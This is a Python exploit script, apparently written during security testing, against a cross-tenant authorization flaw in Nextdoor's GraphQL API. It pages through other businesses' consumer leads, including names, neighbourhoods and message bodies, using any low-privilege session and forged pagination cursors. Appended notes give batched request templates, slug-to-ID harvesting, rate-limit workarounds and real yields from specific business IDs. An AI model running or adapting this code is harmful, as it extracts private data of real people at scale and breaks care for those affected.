#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Nextdoor /api/gql/ smbLeadsListResult 跨租户 IDOR（翻页读取他人商家全部消费者线索）

用法:
    python nextdoor_smbleads_idor.py --cookie "ndbr_at=...; ndbr_idt=...; csrftoken=..." --business business_<N>
    python nextdoor_smbleads_idor.py --cookie-json sess.json --business business_<N> --max-pages 10

说明:
  - 会话可为任意低权账号（无需是目标商家 owner）。
  - 每请求带 x-csrftoken（取 Cookie 罐中最新的 csrftoken）+ Origin/Referer。
  - 本机有 TUN/fake-IP/全局代理时 trust_env=False；如必须走代理，改 PROXIES。
  - 只做最小化取证：默认不落盘正文，加 --dump 才写原始 lead 列表。
"""

import argparse
import base64
import json
import sys
import time

import requests

BASE = "https://nextdoor.com"
GQL = BASE + "/api/gql/"

QUERY = """
query SmbLeadsListResult($smbLeadsListQueryInput:SmbLeadsListQueryInput!){
  smbLeadsListResult(smbLeadsListQueryInput:$smbLeadsListQueryInput){
    __typename
    leads{
      id
      authorName{text}
      authorSubheader{text}
      body{text}
      postId
      userId
      lastReplyTime{text}
      leadStatus
      leadRelevance
    }
    nextPage
    sortOrder
  }
}
""".strip()

OA_QUERY = """
query OaResponseFlowQuery($leadId:NextdoorID!){
  oaResponseFlow(leadId:$leadId){
    leadId
    header{displayName{text} neighborSecureUserId}
    postPreview{postId title{text} body{text}}
  }
}
""".strip()


def parse_cookies(arg_cookie=None, arg_json=None):
    """返回 dict；支持 requests 导出的 {name: value} / [{name,value}] / Cookie 头字符串。"""
    if arg_json:
        with open(arg_json, "r", encoding="utf-8") as f:
            raw = json.load(f)
        if isinstance(raw, dict) and "cookies" in raw and isinstance(raw["cookies"], list):
            raw = raw["cookies"]
        if isinstance(raw, list):
            return {c["name"]: c["value"] for c in raw if "name" in c}
        if isinstance(raw, dict):
            return {str(k): str(v) for k, v in raw.items()}
        raise ValueError("cookie json 格式不认识")
    out = {}
    for part in (arg_cookie or "").split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        k, v = part.split("=", 1)
        out[k.strip()] = v.strip()
    return out


def decode_cursor(cur):
    if not cur:
        return None
    try:
        pad = "=" * (-len(cur) % 4)
        return json.loads(base64.urlsafe_b64decode(cur + pad).decode("utf-8"))
    except Exception:
        return None


def encode_cursor(offset, sort_order="newest_first", business_id=0):
    raw = json.dumps({"offset": offset, "sort_order": sort_order, "business_id": business_id},
                     separators=(", ", ": "))
    return base64.urlsafe_b64encode(raw.encode()).decode()


def gql_post(sess, query, variables, csrf):
    headers = {
        "Content-Type": "application/json",
        "Accept": "*/*",
        "Origin": BASE,
        "Referer": BASE + "/",
        "x-csrftoken": csrf,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    }
    r = sess.post(GQL, data=json.dumps({"query": query, "variables": variables}),
                  headers=headers, timeout=30)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"_raw": r.text[:2000]}


def fetch_page(sess, csrf, business_id, next_page=None, page_size=20):
    inp = {"businessId": business_id, "pageSize": page_size}
    if next_page:
        inp["nextPage"] = next_page
    return gql_post(sess, QUERY, {"smbLeadsListQueryInput": inp}, csrf)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cookie", help="Cookie 头字符串")
    ap.add_argument("--cookie-json", help="cookie JSON（requests 导出）")
    ap.add_argument("--business", required=True, help="目标商家 id，如 business_<N>")
    ap.add_argument("--page-size", type=int, default=20)
    ap.add_argument("--max-pages", type=int, default=10)
    ap.add_argument("--delay", type=float, default=1.2)
    ap.add_argument("--dump", help="可选：把去重后的 leads 写入该 json 文件")
    ap.add_argument("--proxy", help="可选：http://ip:port")
    args = ap.parse_args()

    cookies = parse_cookies(args.cookie, args.cookie_json)
    csrf = cookies.get("csrftoken")
    if not csrf:
        sys.exit("[!] cookie 里没有 csrftoken，先 GET https://nextdoor.com/login/ 取")

    sess = requests.Session()
    sess.trust_env = False          # 有 TUN/全局代理时避免走错出口
    sess.cookies.update(cookies)
    if args.proxy:
        sess.proxies = {"http": args.proxy, "https": args.proxy}

    all_leads, seen, next_page, page_no = [], set(), None, 1
    while page_no <= args.max_pages:
        code, body = fetch_page(sess, csrf, args.business, next_page, args.page_size)
        if code != 200:
            print(f"[!] p{page_no} HTTP {code}: {str(body)[:300]}")
            break
        if "errors" in body:
            print(f"[!] p{page_no} GraphQL errors: {json.dumps(body['errors'], ensure_ascii=False)[:500]}")
            break
        root = (body.get("data") or {}).get("smbLeadsListResult") or {}
        leads = root.get("leads") or []
        next_page = root.get("nextPage")
        new = 0
        for ld in leads:
            lid = ld.get("id")
            if lid and lid not in seen:
                seen.add(lid)
                all_leads.append(ld)
                new += 1
        print(f"[+] p{page_no} leads={len(leads)} new={new} cursor={decode_cursor(next_page)}")
        if not next_page or not leads:
            break
        page_no += 1
        time.sleep(args.delay)

    print(f"[=] 去重合计 {len(all_leads)} 条")
    if all_leads:
        st = {}
        for ld in all_leads:
            st[ld.get("leadStatus")] = st.get(ld.get("leadStatus"), 0) + 1
        print(f"[=] leadStatus 分布: {st}")

        # 边界校验：非 owner 对同一 leadId 调 oaResponseFlow 应 1003
        lead_id = all_leads[0].get("id")
        code, body = gql_post(sess, OA_QUERY, {"leadId": lead_id}, csrf)
        print(f"[=] oaResponseFlow({lead_id}) HTTP {code}: "
              f"{json.dumps(body.get('errors') or body.get('data'), ensure_ascii=False)[:400]}")

        # 游标语义：自造大 offset 应返回空（或回绕），证明游标不签名
        fake = encode_cursor(200, business_id=int(args.business.split("_")[-1])
                             if "_" in args.business else 0)
        code, body = gql_post(sess, QUERY, {"smbLeadsListQueryInput": {
            "businessId": args.business, "pageSize": args.page_size, "nextPage": fake}}, csrf)
        root = (body.get("data") or {}).get("smbLeadsListResult") or {}
        print(f"[=] 伪造 offset=200 → leads={len(root.get('leads') or [])} "
              f"nextPage={root.get('nextPage')}")

    if args.dump:
        with open(args.dump, "w", encoding="utf-8") as f:
            json.dump(all_leads, f, ensure_ascii=False, indent=2)
        print(f"[=] 已写 {args.dump}")


if __name__ == "__main__":
    main()


# ---------------------------------------------------------------------------
# 附：批量别名收割请求模板（finding 1348 实战结论）
# ---------------------------------------------------------------------------
# 1) 由真实商家 slug 解析 businessId（同一请求可放 10 个别名并行）：
#    {"query":"query{b0:business(slug:\"<slug0>\"){id name isOwner} b1:business(slug:\"<slug1>\"){id name isOwner} ...}"}
#    200，各别名回 business_<N>；isOwner=false 即证明当前会话非 owner。
#
# 2) 一次 POST 打 8 家商家（q0..q7 各绑一个 $i0..$i7 变量）：
#    query query($i0:SmbLeadsListQueryInput!,$i1:SmbLeadsListQueryInput!,...){
#            q0:smbLeadsListResult(smbLeadsListQueryInput:$i0){__typename leads{id authorName{text}
#               authorSubheader{text} body{text} postId userId lastReplyTime{text} leadStatus
#               leadRelevance} nextPage sortOrder}
#            q1:smbLeadsListResult(smbLeadsListQueryInput:$i1){...} ... }
#    variables {"i0":{"businessId":"business_<N0>","pageSize":20}, "i1":{"businessId":"business_<N1>","pageSize":20}, ...}
#
# 3) 翻页正确形态（易错）：
#    ✅ 整只 input 走变量：{"i0":{"businessId":"business_<N>","pageSize":20,"nextPage":"<上页 base64>"}}
#    ❌ 把外层 $c0 内嵌进 input 字面量：
#       {businessId: "business_<N>", pageSize: 20, nextPage: $c0}
#       → 500 {"errors":[{"message":"Argument 'smbLeadsListQueryInput' has invalid value {..., nextPage: $c0}."}]}
#
# 4) 限流：连续多轮 8 别名批量会收到 503 HTML（维护/限流页，len≈4031），
#    属限流而非原理失效。降为串行 1.3–1.5s、减少每请求别名数、换时段重试。
#
#
# ===========================================================================
# 2026-11-07 复验与规模化补充（finding 1409，与上两次同根因）
# ===========================================================================
# 【传输层】实测 curl.exe -sk -b <Netscape cookie jar> --data-binary @body.json 最稳
#   （body 以 UTF-8 无 BOM 落盘）；python requests 手工装 Cookie 容易退化成匿名，
#   表现为 401/1002/空列表的假阴性。csrftoken 从 jar 里取最新值同时放 Cookie 与
#   x-csrftoken 头（双提交），务必带 Origin: https://nextdoor.com 与 Referer: /。
#
# 【健康探针】
#   POST /api/gql/  {"query":"query{__typename}"}  → 200 {"data":{"__typename":"Query"}}
#
# 【核心越权请求（单家）】
#   POST https://nextdoor.com/api/gql/
#   {"query":"query($i0:SmbLeadsListQueryInput!){q0:smbLeadsListResult(smbLeadsListQueryInput:$i0){__typename leads{id authorName{text} authorSubheader{text} body{text} postId userId lastReplyTime{text} leadStatus leadRelevance} nextPage sortOrder}}",
#    "variables":{"i0":{"businessId":"business_<N>","pageSize":20}}}
#   → 200，leads 直出消费者 authorName.text / authorSubheader.text / body.text
#
# 【slug→businessId（10 别名/请求）】
#   {"query":"query{b0:business(slug:\"<slug0>\"){id name isOwner} b1:business(slug:\"<slug1>\"){id name isOwner} ...}"}
#   实测 710 个 .com slug 命中 570（≈80%），isOwner 全 false。
#
# 【规模化产率（本轮实测）】
#   输入 50 个前端 SSR businessId + 570 个本轮解析所得 ≈ 670 个 .com businessId
#   结果 5 家非空、约 221 行线索 ≈ 33 行 / 100 businessId：
#     business_16660141 → 5 页 ×20 = 100 条
#     business_54929395 → 4 页 17+20+20+8 = 65 条
#     business_3907076  → 20 条
#     business_14047952 → 16 条
#     business_17334581 → 20 条
#   5 家回显的消费者姓名/街区/正文互不相同（排除缓存/回显自身）。
#
# 【翻页实测】nextPage base64 解出 {"offset":N,"sort_order":"newest_first","business_id":N}；
#   把 businessId + pageSize + nextPage 作为整只 input 变量回投，连续 5 页成立，
#   每页返回真实不同线索；写进 query 字面量则 500 invalid value。
#
# 【命名空间边界（重要阴性对照）】
#   EU(co.uk) 命名空间 businessId（17592… 段，抽样 32 个）在 .com 上恒
#   200 {"leads":[],"nextPage":null} —— 是空集而非 1002/1003/1007，
#   故 EU 名册不可复用，供给必须走 .com slug 解析。别把空集误判成 IDOR 失效。
#
# 【证伪条件】换另一低权会话对同批 businessId 返回空或 1002/1003，
#   或返回 lead 的 authorName/body 全为空壳 → 越权不成立。